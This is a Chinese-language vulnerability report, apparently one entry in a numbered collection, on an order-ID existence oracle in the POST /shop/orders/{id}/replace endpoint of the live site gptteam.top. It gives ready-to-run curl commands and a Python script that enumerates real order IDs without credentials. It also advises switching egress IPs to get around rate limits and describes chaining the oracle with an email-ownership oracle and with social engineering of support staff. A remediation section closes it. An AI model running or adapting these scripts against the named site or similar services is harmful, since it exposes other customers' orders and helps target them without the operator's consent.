# gptteam.top：POST /shop/orders/{id}/replace 零鉴权订单号存在性 oracle

## 0. 原理
`/shop/orders/{order_id}/replace` 是「换车/换席位」业务接口，正常调用需要 session 里的 `verified_orders[order_id]`（proof 验证后写入，30 分钟有效）。但它的**前置鉴权顺序是：先查订单是否存在 → 再查验证态**：
- 订单不存在 → 直接 404 `{"detail":"没有这笔订单"}`；
- 订单存在、但当前 session 没有该单验证态 → 403 `{"detail":"请先完成验证码再查单"}`。

因此，即使零 Cookie、零 `lookup_pass`、零 `proof`、请求体为空，也能靠 403/404 判定任意数字 order_id 是否真实存在。该接口只接受 POST（GET 返回 405），且不读 body —— body 有没有、内容是什么都不影响判定。

## 1. 前置条件
- 目标可达；本机有代理环境变量时加 `--noproxy '*'`。
- 不需要账号、Cookie、验证码、proof、请求体。
- order_id 为自增整数，从 1 起连续分配（实测 179 / 189 / 76 存在，1 / 999999 不存在）。
- 同 IP 连续请求约 12–20 次会触发 `429 {"detail":"操作太频繁，请 21 秒后再试"}`，退避 22–25s，或换出口 IP。

## 2. 基线校准（必做，先排除网关统一 403/404）
```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

# 已知不存在的高位 id + 已知存在的低位 id 各打一次
curl -sk --noproxy '*' -A "$UA" -o /dev/null -w '%{http_code}\n' \
  -X POST https://gptteam.top/shop/orders/999999/replace
curl -sk --noproxy '*' -A "$UA" -o /dev/null -w '%{http_code}\n' \
  -X POST https://gptteam.top/shop/orders/179/replace
```
期望：`999999 → 404`，`179 → 403`。若两者同码，说明被 CDN/WAF 统一改写，换路径（`/shop/invoices/{id}`）或换出口再校准。

## 3. 单发验证
```bash
# 存在（他人订单，含已关闭/已付款）
curl -sk --noproxy '*' -A "$UA" -i -X POST https://gptteam.top/shop/orders/76/replace
# HTTP/2 403
# {"detail":"请先完成验证码再查单"}

# 不存在
curl -sk --noproxy '*' -A "$UA" -i -X POST https://gptteam.top/shop/orders/999999/replace
# HTTP/2 404
# {"detail":"没有这笔订单"}

# 空 body 不影响判定
curl -sk --noproxy '*' -A "$UA" -X POST https://gptteam.top/shop/orders/1/replace \
  -H 'Content-Type: application/json' -d '{}'
# HTTP/2 404 {"detail":"没有这笔订单"}

# 方法对照：GET 不走该逻辑
curl -sk --noproxy '*' -A "$UA" -i https://gptteam.top/shop/orders/179/replace
# HTTP/2 405 {"detail":"Method Not Allowed"}
```

## 4. 批量枚举脚本
```python
import time, requests
BASE = "https://gptteam.top"
UA = {"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                    "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"}
s = requests.Session()
s.trust_env = False          # 强制直连，避免环境代理干扰
exists = []
for oid in range(1, 2001):
    r = s.post(f"{BASE}/shop/orders/{oid}/replace", headers=UA, timeout=15)
    if r.status_code == 403:
        exists.append(oid)
        print("EXISTS", oid, r.text[:80])
    elif r.status_code == 404:
        pass
    elif r.status_code == 429:
        time.sleep(23)
    else:
        print("ODD", oid, r.status_code, r.text[:120])
    time.sleep(0.6)          # ~1.5 req/s，避免 429
print("total existing:", len(exists), exists[:20], "...", exists[-5:])
```
输出解释：`exists` 就是全站真实订单 id 集合。连续段用于推断订单总量与增长节奏（隔天再跑一次取差集），稀疏命中段多为早期/清理后的订单。

## 5. 判据（缺一不算成立）
1. `POST /shop/orders/999999/replace`（零 Cookie、无 body）→ 404 `没有这笔订单`。
2. `POST /shop/orders/{存在id}/replace`（零 Cookie、无 body）→ 403 `请先完成验证码再查单`。
3. 存在性结论与独立通道一致：带真实订单 token 的 `GET /shop/orders/{token}/status` 返回 200，且 `GET /shop/orders/{token}/invoice` 回显的数字 `order_id` 等于被判存在的 id。
4. 方法对照：`GET /shop/orders/{id}/replace` → 405，说明 oracle 只在 POST 上暴露。

## 6. 失败原因排查
| 现象 | 原因 / 处理 |
|---|---|
| 所有 id 都 403 | session 里恰好带了某单的 `verified_orders`？用全新无 Cookie 客户端；或网关把 404 改写成 403，改用 `/shop/invoices/{id}` 校准 |
| 所有 id 都 404 | 路径拼错（必须是 `/shop/orders/<数字>/replace`，不要带 token）、方法错（必须是 POST），或目标已下线该路由 |
| 405 `Method Not Allowed` | 用了 GET/PUT；该接口只收 POST |
| 401/302 | 目标前置策略变更或需要登录，退回 `/shop/invoices/{id}` 同族 oracle |
| 429 `操作太频繁` | IP 级限流，sleep 22–25s 或换出口 |
| 403 文案变成「请先输入这笔订单的购买凭证」 | 当前 session 已对该单有 30 分钟验证态（说明该 id 存在且属于当前邮箱），仍是「存在」信号 |

## 7. 与库内同族条目的关系
- #600（`GET /shop/invoices/{id}` 403/404 三态 oracle）覆盖的是 GET 入口与「订单是否存在 + 邮箱归属」双重判定；本条是**同一后端判定逻辑的第二条无凭据入口**，POST、无需 body、不接收 GET，限流与 WAF 规则独立，作为交叉验证/备用通道。
- #604 覆盖 `/shop/orders/{id}/replace` 的**已鉴权调用**（proof→verify→replace）；本条覆盖的是它**鉴权失败分支本身的响应差异**，两者互补：先用本条确认 order_id 存在，再用 token 链（#604）拿验证态。
- #589 覆盖算术验证码→任意邮箱 `lookup_pass`；本条不需要该凭据即可枚举。

## 8. 影响
- 零成本全站订单号枚举：无需任何凭据即可确认他人订单是否存在（含已关闭/已付款/历史订单），统计订单总量、增长节奏与业务规模。
- 与邮箱归属 oracle（#600）串联，可先缩小 order_id 范围，再对候选邮箱做归属确认，降低验证码请求次数与 429 概率。
- 为 proof 凭据强度评估、客服社工定位目标订单提供精确 id 空间。

## 9. 修复要点
1. 统一未授权响应：订单不存在与无验证态一律返回同一状态码与同一文案（例如统一 403「请先完成验证码再查单」），或对不存在订单同样走验证流程后再判定。
2. 在路由层先做格式/频率校验，再进业务查询，避免「存在性查询」先于鉴权执行。
3. 对该路径按 IP + 会话做严格限流与异常枚举告警（同一 IP 短时间大量 404/403 交替）。
4. 订单 id 改为不可枚举（随机 UUID/带校验位的非连续编号），从根上消除 oracle 价值。